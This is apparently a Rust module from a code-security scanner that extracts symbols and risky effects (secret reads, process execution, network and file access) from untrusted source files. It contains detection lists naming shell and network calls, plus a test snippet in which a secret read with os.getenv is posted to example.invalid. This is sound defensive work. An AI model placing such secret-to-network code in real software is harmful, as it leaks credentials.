//! Non-executing extraction of bounded, untrusted text into typed graph facts.
//! Delegates Markdown and Tree-sitter AST parsing/symbol extraction to `lattice-extract`
//! while retaining NFRD's security effect detectors, flow modeling, and redacted outputs.
//! Evidence is a line number and digest, not a claim of authority or semantic completeness.
use super::{Graph, GraphError, MAX_NODES};
#[cfg(feature = "ast")]
use crate::hash::sha256_bytes;
use crate::security::{MAX_SCAN_BYTES, Verdict, scan_text};
use lattice_core::FileExtractor as _;
#[cfg(feature = "ast")]
use lattice_extract::ast::{self, AstError, Lang, WalkLimits};
#[cfg(feature = "ast")]
use std::collections::BTreeMap;
use std::fmt::Write as _;

#[cfg(feature = "ast")]
pub use lattice_extract::ast::{MAX_AST_DEPTH, MAX_AST_VISITED};
#[cfg(not(feature = "ast"))]
pub const MAX_AST_DEPTH: usize = 256;
#[cfg(not(feature = "ast"))]
pub const MAX_AST_VISITED: usize = 32768;

#[derive(Clone, Copy, Debug, Eq, PartialEq, Ord, PartialOrd)]
pub enum CodeLang {
    Rust,
    Dart,
    Go,
    Python,
    TypeScript,
}

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum ArtifactKind {
    Markdown,
    SkillText,
    Rust,
    Python,
    TypeScript,
}

#[derive(Clone, Copy, Debug, Eq, PartialEq, Ord, PartialOrd)]
pub enum SymbolKind {
    Module,
    Function,
    TypeDef,
    Import,
    CallSite,
}

impl SymbolKind {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Module => "mod",
            Self::Function => "fn",
            Self::TypeDef => "type",
            Self::Import => "import",
            Self::CallSite => "call",
        }
    }
}

#[derive(Clone, Copy, Debug, Eq, PartialEq, Ord, PartialOrd)]
pub enum EffectKind {
    EnvSecret,
    ProcessExec,
    NetworkIo,
    FilesystemIo,
}

impl EffectKind {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::EnvSecret => "env",
            Self::ProcessExec => "exec",
            Self::NetworkIo => "net",
            Self::FilesystemIo => "fs",
        }
    }
}

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum NodeKind {
    Document,
    Heading {
        level: u8,
    },
    Finding {
        rule: &'static str,
    },
    Symbol {
        kind: SymbolKind,
        fingerprint: [u8; 4],
    },
    Effect {
        kind: EffectKind,
        fingerprint: [u8; 4],
    },
}

#[derive(Clone, Copy, Debug, Eq, PartialEq, Ord, PartialOrd)]
pub enum Relation {
    Contains,
    HasFinding,
    Imports,
    Calls,
    HasEffect,
}

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub struct EvidenceNode {
    pub id: u32,
    pub kind: NodeKind,
    pub line: usize,
}

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum Coverage {
    AtxHeadingsOnly,
    LexicalOnly,
    SyntacticAst,
    SyntaxWithErrors,
}

#[derive(Debug)]
pub struct Extraction {
    pub graph: Graph<u32, Relation>,
    pub nodes: Vec<EvidenceNode>,
    pub coverage: Coverage,
}

#[derive(Clone, Debug, Eq, PartialEq)]
pub enum ExtractError {
    InputLimit,
    OutputLimit,
    UnsupportedKind(&'static str),
    Graph(GraphError<u32>),
}

impl From<GraphError<u32>> for ExtractError {
    fn from(error: GraphError<u32>) -> Self {
        Self::Graph(error)
    }
}

#[cfg(feature = "ast")]
impl From<AstError> for ExtractError {
    fn from(error: AstError) -> Self {
        match error {
            AstError::Grammar => Self::UnsupportedKind("grammar initialization failed"),
            AstError::InputTooLarge { .. }
            | AstError::ParseFailed
            | AstError::DepthLimit { .. }
            | AstError::VisitLimit { .. } => Self::InputLimit,
        }
    }
}

impl std::fmt::Display for ExtractError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{self:?}")
    }
}
impl std::error::Error for ExtractError {}

#[derive(Clone, Debug)]
pub struct AstEffectFact {
    pub kind: EffectKind,
    pub line: usize,
    pub scope_id: u32,
    pub evidence_seed: String,
}

#[derive(Debug)]
pub struct AstAnalysis {
    pub extraction: Extraction,
    pub effects: Vec<AstEffectFact>,
    pub has_syntax_errors: bool,
    pub flow_paths: Vec<(usize, EffectKind)>,
}

#[cfg(feature = "ast")]
fn fp4(s: &str) -> [u8; 4] {
    let d = sha256_bytes(s.as_bytes());
    [d[0], d[1], d[2], d[3]]
}

/// A closed factory: inputs cannot select arbitrary native code or load plugins.
pub fn extract(kind: ArtifactKind, text: &str) -> Result<Extraction, ExtractError> {
    if text.len() > MAX_SCAN_BYTES {
        return Err(ExtractError::InputLimit);
    }
    match kind {
        ArtifactKind::Markdown => MarkdownHeadings.extract(text),
        ArtifactKind::SkillText => SkillFindings.extract(text),
        ArtifactKind::Rust => analyze_code(CodeLang::Rust, text).map(|a| a.extraction),
        ArtifactKind::Python => analyze_code(CodeLang::Python, text).map(|a| a.extraction),
        ArtifactKind::TypeScript => analyze_code(CodeLang::TypeScript, text).map(|a| a.extraction),
    }
}

trait ExtractionStrategy {
    fn extract(&self, text: &str) -> Result<Extraction, ExtractError>;
}

struct Builder {
    nodes: Vec<EvidenceNode>,
    edges: Vec<(u32, Relation, u32)>,
}

impl Builder {
    fn new() -> Self {
        Self {
            nodes: vec![EvidenceNode {
                id: 0,
                kind: NodeKind::Document,
                line: 1,
            }],
            edges: vec![],
        }
    }
    fn append(
        &mut self,
        parent: u32,
        relation: Relation,
        kind: NodeKind,
        line: usize,
    ) -> Result<u32, ExtractError> {
        if self.nodes.len() >= MAX_NODES {
            return Err(ExtractError::InputLimit);
        }
        let id = self.nodes.len() as u32;
        self.nodes.push(EvidenceNode { id, kind, line });
        self.edges.push((parent, relation, id));
        Ok(id)
    }
    fn finish(self, coverage: Coverage) -> Result<Extraction, ExtractError> {
        #[cfg(all(test, feature = "ast"))]
        test_counters::record_per_file_graph_build();
        let mut graph = Graph::new(self.nodes.iter().map(|n| n.id))?;
        for (from, relation, to) in self.edges {
            graph.add_edge(from, relation, to)?;
        }
        Ok(Extraction {
            graph,
            nodes: self.nodes,
            coverage,
        })
    }
}

struct MarkdownHeadings;
impl ExtractionStrategy for MarkdownHeadings {
    fn extract(&self, text: &str) -> Result<Extraction, ExtractError> {
        let input = lattice_core::FileInput {
            rel_path: "document.md",
            content_hash: "",
            bytes: text.as_bytes(),
        };
        let parsed = lattice_extract::extractors::markdown::MarkdownExtractor
            .extract(&input)
            .map_err(|_| ExtractError::InputLimit)?;
        let mut b = Builder::new();
        let mut id_map = std::collections::BTreeMap::new();
        id_map.insert(lattice_core::file_node_id("document.md"), 0u32);
        let mut parent_by_target = std::collections::BTreeMap::new();
        for edge in &parsed.edges {
            if edge.relation == lattice_core::EdgeKind::Contains {
                parent_by_target.insert(edge.target.as_str(), edge.source.as_str());
            }
        }
        for node in &parsed.nodes {
            if node.kind != lattice_core::NodeKind::Heading {
                continue;
            }
            let level = node
                .signature
                .as_deref()
                .and_then(|s| s.strip_prefix('h'))
                .and_then(|n| n.parse::<u8>().ok())
                .unwrap_or(1);
            let parent_u32 = parent_by_target
                .get(node.id.as_str())
                .and_then(|pid| id_map.get(*pid).copied())
                .unwrap_or(0);
            let id = b.append(
                parent_u32,
                Relation::Contains,
                NodeKind::Heading { level },
                node.line,
            )?;
            id_map.insert(node.id.clone(), id);
        }
        b.finish(Coverage::AtxHeadingsOnly)
    }
}

struct SkillFindings;
impl ExtractionStrategy for SkillFindings {
    fn extract(&self, text: &str) -> Result<Extraction, ExtractError> {
        let mut b = Builder::new();
        let report = scan_text(text);
        if report.verdict == Verdict::Incomplete {
            return Err(ExtractError::InputLimit);
        }
        for f in report.findings {
            b.append(
                0,
                Relation::HasFinding,
                NodeKind::Finding { rule: f.rule },
                f.line,
            )?;
        }
        b.finish(Coverage::LexicalOnly)
    }
}

#[cfg(not(feature = "ast"))]
pub fn analyze_code(_lang: CodeLang, text: &str) -> Result<AstAnalysis, ExtractError> {
    if text.len() > MAX_SCAN_BYTES {
        return Err(ExtractError::InputLimit);
    }
    Err(ExtractError::UnsupportedKind("ast feature disabled"))
}

#[cfg(feature = "ast")]
pub(crate) struct AstEffectsAnalysis {
    pub has_syntax_errors: bool,
    pub effects: Vec<AstEffectFact>,
    pub next_scope_id: u32,
    pub scope_lines: BTreeMap<u32, usize>,
}

#[cfg(feature = "ast")]
fn lang_for_code_lang(lang: CodeLang) -> (Lang, &'static str) {
    match lang {
        CodeLang::Rust => (Lang::Rust, "snippet.rs"),
        CodeLang::Dart => (Lang::Dart, "snippet.dart"),
        CodeLang::Go => (Lang::Go, "snippet.go"),
        CodeLang::Python => (Lang::Python, "snippet.py"),
        CodeLang::TypeScript => (Lang::TypeScript, "snippet.ts"),
    }
}

#[cfg(feature = "ast")]
fn lang_for_path(rel_path: &str) -> Lang {
    if rel_path.ends_with(".rs") {
        Lang::Rust
    } else if rel_path.ends_with(".dart") {
        Lang::Dart
    } else if rel_path.ends_with(".go") {
        Lang::Go
    } else if rel_path.ends_with(".py") {
        Lang::Python
    } else if rel_path.ends_with(".tsx") {
        Lang::Tsx
    } else if rel_path.ends_with(".js") {
        Lang::JavaScript
    } else {
        Lang::TypeScript
    }
}

#[cfg(feature = "ast")]
pub fn analyze_code(lang: CodeLang, text: &str) -> Result<AstAnalysis, ExtractError> {
    let (ast_lang, rel_path) = lang_for_code_lang(lang);
    analyze_with_lattice_lang(ast_lang, lang, rel_path, text)
}

#[cfg(feature = "ast")]
pub(crate) fn analyze_code_effects(
    lang: CodeLang,
    text: &str,
) -> Result<AstEffectsAnalysis, ExtractError> {
    let (ast_lang, _) = lang_for_code_lang(lang);
    analyze_effects_with_lattice_lang(ast_lang, lang, text)
}

#[cfg(feature = "ast")]
pub(crate) fn analyze_code_effects_path(
    rel_path: &str,
    lang: CodeLang,
    text: &str,
) -> Result<AstEffectsAnalysis, ExtractError> {
    let ast_lang = lang_for_path(rel_path);
    analyze_effects_with_lattice_lang(ast_lang, lang, text)
}

#[cfg(feature = "ast")]
fn analyze_effects_with_lattice_lang(
    ast_lang: Lang,
    lang: CodeLang,
    text: &str,
) -> Result<AstEffectsAnalysis, ExtractError> {
    let bytes = text.as_bytes();
    #[cfg(test)]
    test_counters::record_ast_parse();
    let tree = ast::parse_with_limit(ast_lang, bytes, MAX_SCAN_BYTES)?;
    let has_syntax_errors = tree.root_node().has_error();

    let mut effects: Vec<AstEffectFact> = Vec::new();
    // Stack of (ast_depth, scope_id)
    let mut scopes: Vec<(usize, u32)> = vec![(0, 0)];
    let mut next_scope_id: u32 = 1;
    let mut scope_lines: BTreeMap<u32, usize> = BTreeMap::new();

    ast::walk_tree(&tree, WalkLimits::DEFAULT, |node, depth| {
        while scopes.last().is_some_and(|(d, _)| *d > depth && *d != 0) {
            scopes.pop();
        }
        let current_scope = scopes.last().map_or(0, |&(_, sid)| sid);
        let kind_str = node.kind();
        let line = node.start_position().row + 1;

        if is_scope_node(lang, kind_str) {
            let sid = next_scope_id;
            next_scope_id = next_scope_id
                .checked_add(1)
                .ok_or(ExtractError::InputLimit)?;
            if next_scope_id as usize > MAX_NODES {
                return Err(ExtractError::InputLimit);
            }
            scope_lines.insert(sid, line);
            scopes.push((depth + 1, sid));
        } else if let Some((call_target, Some(effect_kind))) =
            classify_call_or_effect(lang, node, bytes)
        {
            let seed = format!("{}:{}:{}", effect_kind.as_str(), call_target, line);
            effects.push(AstEffectFact {
                kind: effect_kind,
                line,
                scope_id: current_scope,
                evidence_seed: seed,
            });
        }
        Ok::<(), ExtractError>(())
    })?;

    Ok(AstEffectsAnalysis {
        has_syntax_errors,
        effects,
        next_scope_id,
        scope_lines,
    })
}

#[cfg(feature = "ast")]
fn build_extraction_with_lattice_lang(
    ast_lang: Lang,
    rel_path: &str,
    bytes: &[u8],
    effects_analysis: &AstEffectsAnalysis,
) -> Result<Extraction, ExtractError> {
    let file_input = lattice_core::FileInput {
        rel_path,
        content_hash: "",
        bytes,
    };
    #[cfg(test)]
    test_counters::record_extract_lattice();
    let parsed = match ast_lang {
        Lang::Rust => lattice_extract::extractors::rust::RustExtractor.extract(&file_input),
        Lang::Dart => lattice_extract::extractors::dart::DartExtractor.extract(&file_input),
        Lang::Go => lattice_extract::extractors::go::GoExtractor.extract(&file_input),
        Lang::Python => lattice_extract::extractors::python::PythonExtractor.extract(&file_input),
        Lang::TypeScript => {
            lattice_extract::extractors::js_ts::TypeScriptExtractor.extract(&file_input)
        }
        Lang::Tsx => lattice_extract::extractors::js_ts::TsxExtractor.extract(&file_input),
        Lang::JavaScript => {
            lattice_extract::extractors::js_ts::JavaScriptExtractor.extract(&file_input)
        }
        #[allow(unreachable_patterns)]
        _ => return Err(ExtractError::UnsupportedKind("unsupported language")),
    }
    .map_err(|_| ExtractError::InputLimit)?;

    let mut builder = Builder::new();
    let mut id_map: BTreeMap<String, u32> = BTreeMap::new();
    let mut node_by_line: BTreeMap<usize, u32> = BTreeMap::new();
    id_map.insert(lattice_core::file_node_id(rel_path), 0);

    let mut parent_by_target: BTreeMap<&str, &str> = BTreeMap::new();
    for edge in &parsed.edges {
        if edge.relation == lattice_core::EdgeKind::Contains {
            parent_by_target.insert(edge.target.as_str(), edge.source.as_str());
        }
    }

    for node in &parsed.nodes {
        if node.kind == lattice_core::NodeKind::File {
            continue;
        }
        let sym_kind = match node.kind {
            lattice_core::NodeKind::Module => SymbolKind::Module,
            lattice_core::NodeKind::Function | lattice_core::NodeKind::Method => {
                SymbolKind::Function
            }
            lattice_core::NodeKind::Struct
            | lattice_core::NodeKind::Enum
            | lattice_core::NodeKind::Trait
            | lattice_core::NodeKind::Class
            | lattice_core::NodeKind::Interface => SymbolKind::TypeDef,
            _ => SymbolKind::TypeDef,
        };
        let parent_u32 = parent_by_target
            .get(node.id.as_str())
            .and_then(|pid| id_map.get(*pid).copied())
            .unwrap_or(0);
        let graph_id = builder.append(
            parent_u32,
            Relation::Contains,
            NodeKind::Symbol {
                kind: sym_kind,
                fingerprint: fp4(&node.label),
            },
            node.line,
        )?;
        id_map.insert(node.id.clone(), graph_id);
        node_by_line.entry(node.line).or_insert(graph_id);
    }

    for pref in &parsed.pending_refs {
        let parent_u32 = id_map.get(&pref.from_id).copied().unwrap_or(0);
        match pref.relation {
            lattice_core::EdgeKind::Imports => {
                let _ = builder.append(
                    parent_u32,
                    Relation::Imports,
                    NodeKind::Symbol {
                        kind: SymbolKind::Import,
                        fingerprint: fp4(&pref.target_name),
                    },
                    pref.line,
                )?;
            }
            lattice_core::EdgeKind::Calls => {
                let _ = builder.append(
                    parent_u32,
                    Relation::Calls,
                    NodeKind::Symbol {
                        kind: SymbolKind::CallSite,
                        fingerprint: fp4(&pref.target_name),
                    },
                    pref.line,
                )?;
            }
            _ => {}
        }
    }

    for eff in &effects_analysis.effects {
        let parent_u32 = effects_analysis
            .scope_lines
            .get(&eff.scope_id)
            .and_then(|line| node_by_line.get(line).copied())
            .unwrap_or(0);
        let _ = builder.append(
            parent_u32,
            Relation::HasEffect,
            NodeKind::Effect {
                kind: eff.kind,
                fingerprint: fp4(&eff.evidence_seed),
            },
            eff.line,
        )?;
    }

    let coverage = if effects_analysis.has_syntax_errors {
        Coverage::SyntaxWithErrors
    } else {
        Coverage::SyntacticAst
    };
    builder.finish(coverage)
}

#[cfg(feature = "ast")]
fn analyze_with_lattice_lang(
    ast_lang: Lang,
    lang: CodeLang,
    rel_path: &str,
    text: &str,
) -> Result<AstAnalysis, ExtractError> {
    let effects_analysis = analyze_effects_with_lattice_lang(ast_lang, lang, text)?;
    let extraction =
        build_extraction_with_lattice_lang(ast_lang, rel_path, text.as_bytes(), &effects_analysis)?;
    let flow_paths =
        compute_scope_flows(effects_analysis.next_scope_id, &effects_analysis.effects)?;
    Ok(AstAnalysis {
        extraction,
        effects: effects_analysis.effects,
        has_syntax_errors: effects_analysis.has_syntax_errors,
        flow_paths,
    })
}

#[cfg(feature = "ast")]
pub(crate) fn compute_scope_flows(
    next_scope_id: u32,
    effects: &[AstEffectFact],
) -> Result<Vec<(usize, EffectKind)>, ExtractError> {
    use crate::security::flow::{Coverage as FlowCoverage, FlowRelation, secret_to_network};
    if effects.is_empty() {
        return Ok(Vec::new());
    }
    let base = next_scope_id;
    let total = base as usize + effects.len();
    if total > MAX_NODES {
        return Err(ExtractError::InputLimit);
    }
    let mut fg = Graph::new(0..total as u32)?;
    let mut sources = Vec::new();
    let mut sinks = Vec::new();
    let mut sink_meta = BTreeMap::new();

    for (idx, eff) in effects.iter().enumerate() {
        let eff_id = base + idx as u32;
        match eff.kind {
            EffectKind::EnvSecret => {
                fg.add_edge(eff_id, FlowRelation::DataFlow, eff.scope_id)?;
                if sources.len() < 32 {
                    sources.push(eff_id);
                }
            }
            EffectKind::NetworkIo | EffectKind::ProcessExec => {
                fg.add_edge(eff.scope_id, FlowRelation::DataFlow, eff_id)?;
                if sinks.len() < 32 {
                    sinks.push(eff_id);
                    sink_meta.insert(eff_id, (eff.line, eff.kind));
                }
            }
            EffectKind::FilesystemIo => {}
        }
    }
    if sources.is_empty() || sinks.is_empty() {
        return Ok(Vec::new());
    }
    let report = secret_to_network(&fg, &sources, &sinks, FlowCoverage::Partial)?;
    let mut matched = Vec::new();
    for path in report.paths {
        if let Some(last) = path.last()
            && let Some(&meta) = sink_meta.get(last)
            && !matched.contains(&meta)
        {
            matched.push(meta);
        }
    }
    Ok(matched)
}

#[cfg(feature = "ast")]
fn is_scope_node(lang: CodeLang, kind: &str) -> bool {
    match lang {
        CodeLang::Rust => matches!(
            kind,
            "mod_item"
                | "function_item"
                | "struct_item"
                | "enum_item"
                | "trait_item"
                | "type_item"
                | "impl_item"
        ),
        CodeLang::Dart => matches!(
            kind,
            "class_definition"
                | "class_declaration"
                | "mixin_declaration"
                | "extension_declaration"
                | "function_body"
        ),
        CodeLang::Go => matches!(
            kind,
            "function_declaration" | "method_declaration" | "type_spec"
        ),
        CodeLang::Python => matches!(kind, "function_definition" | "class_definition"),
        CodeLang::TypeScript => matches!(
            kind,
            "internal_module"
                | "module"
                | "function_declaration"
                | "method_definition"
                | "class_declaration"
                | "interface_declaration"
                | "type_alias_declaration"
                | "enum_declaration"
        ),
    }
}

#[cfg(feature = "ast")]
fn node_text<'a>(node: ast::tree_sitter::Node<'_>, bytes: &'a [u8]) -> &'a str {
    let range = node.byte_range();
    let end = range.end.min(bytes.len());
    let start = range.start.min(end);
    std::str::from_utf8(&bytes[start..end]).unwrap_or("")
}

#[cfg(feature = "ast")]
fn compact_ident(raw: &str) -> String {
    let first_line = raw.lines().next().unwrap_or("").trim();
    first_line.chars().take(96).collect()
}

#[cfg(feature = "ast")]
fn detect_go_effect(callee: &str) -> Option<EffectKind> {
    if matches!(callee, "os.Getenv" | "os.LookupEnv" | "os.Environ") {
        Some(EffectKind::EnvSecret)
    } else if matches!(callee, "exec.Command" | "exec.CommandContext") {
        Some(EffectKind::ProcessExec)
    } else if callee.starts_with("http.") || callee.starts_with("net.Dial") {
        Some(EffectKind::NetworkIo)
    } else if matches!(
        callee,
        "os.ReadFile" | "os.WriteFile" | "os.Open" | "os.Create" | "os.Remove"
    ) {
        Some(EffectKind::FilesystemIo)
    } else {
        None
    }
}

#[cfg(feature = "ast")]
fn detect_dart_effect(txt: &str) -> Option<EffectKind> {
    if txt.contains("Platform.environment") {
        Some(EffectKind::EnvSecret)
    } else if txt.contains("Process.run") || txt.contains("Process.start") {
        Some(EffectKind::ProcessExec)
    } else if txt.contains("HttpClient") || txt.contains("http.get") || txt.contains("http.post") {
        Some(EffectKind::NetworkIo)
    } else if txt.starts_with("File(") || txt.starts_with("Directory(") {
        Some(EffectKind::FilesystemIo)
    } else {
        None
    }
}

#[cfg(feature = "ast")]
fn classify_call_or_effect(
    lang: CodeLang,
    node: ast::tree_sitter::Node<'_>,
    bytes: &[u8],
) -> Option<(String, Option<EffectKind>)> {
    let k = node.kind();
    match lang {
        CodeLang::Rust => {
            if k == "call_expression" {
                let callee = node
                    .child_by_field_name("function")
                    .map(|n| compact_ident(node_text(n, bytes)))
                    .unwrap_or_default();
                let eff = detect_rust_effect(&callee);
                return Some((callee, eff));
            }
            if k == "macro_invocation" {
                let mac = node
                    .child_by_field_name("macro")
                    .map(|n| compact_ident(node_text(n, bytes)))
                    .unwrap_or_default();
                let eff = if matches!(mac.as_str(), "env" | "option_env" | "std::env") {
                    Some(EffectKind::EnvSecret)
                } else {
                    None
                };
                return Some((format!("{mac}!"), eff));
            }
            None
        }
        CodeLang::Go => {
            if k == "call_expression" {
                let callee = node
                    .child_by_field_name("function")
                    .map(|n| compact_ident(node_text(n, bytes)))
                    .unwrap_or_default();
                let eff = detect_go_effect(&callee);
                return Some((callee, eff));
            }
            None
        }
        CodeLang::Dart => {
            if matches!(k, "postfix_expression" | "selector" | "member_access") {
                let txt = compact_ident(node_text(node, bytes));
                if let Some(eff) = detect_dart_effect(&txt) {
                    return Some((txt, Some(eff)));
                }
            }
            None
        }
        CodeLang::Python => {
            if k == "call" {
                let callee = node
                    .child_by_field_name("function")
                    .map(|n| compact_ident(node_text(n, bytes)))
                    .unwrap_or_default();
                let eff = detect_python_effect(&callee);
                return Some((callee, eff));
            }
            if k == "subscript" || k == "attribute" {
                let txt = compact_ident(node_text(node, bytes));
                if txt.starts_with("os.environ") {
                    return Some((String::new(), Some(EffectKind::EnvSecret)));
                }
            }
            None
        }
        CodeLang::TypeScript => {
            if k == "call_expression" || k == "new_expression" {
                let field = if k == "call_expression" {
                    "function"
                } else {
                    "constructor"
                };
                let callee = node
                    .child_by_field_name(field)
                    .map(|n| compact_ident(node_text(n, bytes)))
                    .unwrap_or_default();
                let eff = detect_ts_effect(&callee);
                return Some((callee, eff));
            }
            if k == "member_expression" {
                let txt = compact_ident(node_text(node, bytes));
                if txt == "process.env" || txt == "Deno.env" {
                    return Some((String::new(), Some(EffectKind::EnvSecret)));
                }
            }
            None
        }
    }
}

#[cfg(feature = "ast")]
fn detect_rust_effect(callee: &str) -> Option<EffectKind> {
    let s = callee.replace(' ', "");
    if s.contains("env::var") || s.contains("env::vars") {
        Some(EffectKind::EnvSecret)
    } else if s.contains("Command::new") || s.contains("process::Command") {
        Some(EffectKind::ProcessExec)
    } else if s.contains("TcpStream::")
        || s.contains("UdpSocket::")
        || s.contains("TcpListener::")
        || s.contains("reqwest::")
        || s.contains("ureq::")
    {
        Some(EffectKind::NetworkIo)
    } else if s.contains("fs::read")
        || s.contains("fs::write")
        || s.contains("fs::remove")
        || s.contains("File::open")
        || s.contains("File::create")
        || s.contains("OpenOptions::new")
    {
        Some(EffectKind::FilesystemIo)
    } else {
        None
    }
}

#[cfg(feature = "ast")]
fn detect_python_effect(callee: &str) -> Option<EffectKind> {
    let s = callee.replace(' ', "");
    if s.starts_with("os.getenv") || s.starts_with("os.environ.get") {
        Some(EffectKind::EnvSecret)
    } else if s.starts_with("subprocess.")
        || matches!(
            s.as_str(),
            "os.system" | "os.popen" | "pty.spawn" | "eval" | "exec"
        )
    {
        Some(EffectKind::ProcessExec)
    } else if s.starts_with("requests.")
        || s.starts_with("urllib.")
        || s.starts_with("httpx.")
        || s.starts_with("socket.")
        || s.starts_with("http.client.")
    {
        Some(EffectKind::NetworkIo)
    } else if s == "open"
        || s.starts_with("pathlib.Path")
        || s.starts_with("shutil.")
        || matches!(s.as_str(), "os.remove" | "os.unlink")
    {
        Some(EffectKind::FilesystemIo)
    } else {
        None
    }
}

#[cfg(feature = "ast")]
fn detect_ts_effect(callee: &str) -> Option<EffectKind> {
    let s = callee.replace(' ', "");
    if s.starts_with("Deno.env.") {
        Some(EffectKind::EnvSecret)
    } else if matches!(
        s.as_str(),
        "exec" | "execSync" | "spawn" | "spawnSync" | "execFile" | "eval" | "Function"
    ) || s.starts_with("child_process.")
        || s.contains("Deno.Command")
    {
        Some(EffectKind::ProcessExec)
    } else if matches!(s.as_str(), "fetch" | "WebSocket" | "XMLHttpRequest")
        || s.starts_with("http.")
        || s.starts_with("https.")
        || s.starts_with("axios.")
        || s.starts_with("net.")
    {
        Some(EffectKind::NetworkIo)
    } else if s.starts_with("fs.") || s.starts_with("Deno.read") || s.starts_with("Deno.write") {
        Some(EffectKind::FilesystemIo)
    } else {
        None
    }
}

impl Extraction {
    pub fn render_tsv(&self, budget: usize) -> Result<String, ExtractError> {
        let text = self.to_tsv();
        if text.len() > budget.min(MAX_SCAN_BYTES) {
            return Err(ExtractError::OutputLimit);
        }
        Ok(text)
    }

    /// No untrusted titles, identifiers, snippets or URLs are reflected in the output.
    pub fn to_tsv(&self) -> String {
        let mut out = format!(
            "trust: untrusted\ncoverage: {:?}; not a safety verdict\nid\tkind\tline\n",
            self.coverage
        );
        for node in &self.nodes {
            let kind = match node.kind {
                NodeKind::Document => "document".to_string(),
                NodeKind::Heading { level } => format!("heading-{level}"),
                NodeKind::Finding { rule } => format!("finding:{rule}"),
                NodeKind::Symbol { kind, fingerprint } => format!(
                    "symbol:{}:{:02x}{:02x}{:02x}{:02x}",
                    kind.as_str(),
                    fingerprint[0],
                    fingerprint[1],
                    fingerprint[2],
                    fingerprint[3]
                ),
                NodeKind::Effect { kind, fingerprint } => format!(
                    "effect:{}:{:02x}{:02x}{:02x}{:02x}",
                    kind.as_str(),
                    fingerprint[0],
                    fingerprint[1],
                    fingerprint[2],
                    fingerprint[3]
                ),
            };
            let _ = writeln!(out, "{}\t{}\t{}", node.id, kind, node.line);
        }
        out.push_str("source\trelation\ttarget\n");
        for node in &self.nodes {
            if let Ok(links) = self.graph.outgoing(&node.id) {
                for (relation, target) in links {
                    let _ = writeln!(out, "{}\t{:?}\t{}", node.id, relation, target);
                }
            }
        }
        out
    }
}

#[cfg(all(test, feature = "ast"))]
pub(crate) mod test_counters {
    use std::cell::Cell;

    #[derive(Clone, Copy, Debug, Default, Eq, PartialEq)]
    pub(crate) struct ParseCounts {
        pub ast_parse_calls: usize,
        pub extract_lattice_calls: usize,
        pub per_file_graph_builds: usize,
        pub workspace_lattice_extract_calls: usize,
    }

    thread_local! {
        static COUNTS: Cell<ParseCounts> = const { Cell::new(ParseCounts {
            ast_parse_calls: 0,
            extract_lattice_calls: 0,
            per_file_graph_builds: 0,
            workspace_lattice_extract_calls: 0,
        }) };
    }

    pub(crate) fn reset() {
        COUNTS.with(|c| c.set(ParseCounts::default()));
    }

    pub(crate) fn snapshot() -> ParseCounts {
        COUNTS.with(Cell::get)
    }

    pub(crate) fn record_ast_parse() {
        COUNTS.with(|c| {
            let mut v = c.get();
            v.ast_parse_calls += 1;
            c.set(v);
        });
    }

    pub(crate) fn record_extract_lattice() {
        COUNTS.with(|c| {
            let mut v = c.get();
            v.extract_lattice_calls += 1;
            c.set(v);
        });
    }

    pub(crate) fn record_per_file_graph_build() {
        COUNTS.with(|c| {
            let mut v = c.get();
            v.per_file_graph_builds += 1;
            c.set(v);
        });
    }

    pub(crate) fn record_workspace_lattice_extract() {
        COUNTS.with(|c| {
            let mut v = c.get();
            v.workspace_lattice_extract_calls += 1;
            c.set(v);
        });
    }
}

#[cfg(all(test, feature = "ast"))]
mod tests {
    use super::test_counters::{self, ParseCounts};
    use super::{ArtifactKind, CodeLang, analyze_code, extract};
    use crate::graph::workspace::{RawWorkspaceFile, build_snapshot};
    use crate::security::{ScanTarget, Verdict, scan_target};

    #[test]
    fn inspect_code_parses_once_without_symbol_extraction_or_per_file_graph() {
        let cases = [
            (
                ScanTarget::Rust,
                "use std::fs;\npub fn load() { let _ = fs::read_to_string(\"a.txt\"); }\n",
                Verdict::Review,
            ),
            (
                ScanTarget::Python,
                "import os, requests\ndef leak():\n    t = os.getenv('K')\n    requests.post('https://example.invalid', data=t)\n",
                Verdict::Block,
            ),
            (
                ScanTarget::TypeScript,
                "export function clean(x: number): number { return x + 1; }\n",
                Verdict::NoFindings,
            ),
            (
                ScanTarget::TypeScript,
                "function broken( { return 1; ",
                Verdict::Incomplete,
            ),
        ];

        for (target, src, expected_verdict) in cases {
            test_counters::reset();
            let report = scan_target(target, src);
            assert_eq!(report.verdict, expected_verdict);
            assert_eq!(
                test_counters::snapshot(),
                ParseCounts {
                    ast_parse_calls: 1,
                    extract_lattice_calls: 0,
                    per_file_graph_builds: 0,
                    workspace_lattice_extract_calls: 0,
                },
                "unexpected parse/graph counts for {target:?}"
            );
        }
    }

    #[test]
    fn build_snapshot_runs_one_effects_parse_and_one_lattice_extract_without_per_file_graph() {
        let inputs = vec![
            RawWorkspaceFile {
                rel_path: "src/lib.rs".into(),
                content: "pub fn run() { let _ = std::fs::read_to_string(\"cfg\"); }\n".into(),
            },
            RawWorkspaceFile {
                rel_path: "scripts/tool.py".into(),
                content: "import os\ndef read_env():\n    return os.getenv('TOKEN')\n".into(),
            },
            RawWorkspaceFile {
                rel_path: "web/app.ts".into(),
                content: "export function ping() { fetch('https://example.invalid'); }\n".into(),
            },
            RawWorkspaceFile {
                rel_path: "cmd/main.go".into(),
                content: "package main\nimport \"os\"\nfunc main() { _ = os.Getenv(\"K\") }\n"
                    .into(),
            },
            RawWorkspaceFile {
                rel_path: "app/main.dart".into(),
                content: "import 'dart:io';\nvoid main() { final _ = Platform.environment; }\n"
                    .into(),
            },
            RawWorkspaceFile {
                rel_path: "README.txt".into(),
                content: "unsupported file".into(),
            },
        ];

        test_counters::reset();
        let snap = build_snapshot(inputs, vec![], vec![]).unwrap();
        assert_eq!(snap.files.len(), 5);
        assert_eq!(snap.unsupported_files, vec!["README.txt"]);
        assert_eq!(
            test_counters::snapshot(),
            ParseCounts {
                ast_parse_calls: 5,
                extract_lattice_calls: 0,
                per_file_graph_builds: 0,
                workspace_lattice_extract_calls: 5,
            }
        );
    }

    #[test]
    fn extract_and_analyze_code_still_build_single_file_graph() {
        let rust_src = "pub fn run() { let _ = std::process::Command::new(\"ls\"); }\n";

        test_counters::reset();
        let ext = extract(ArtifactKind::Rust, rust_src).unwrap();
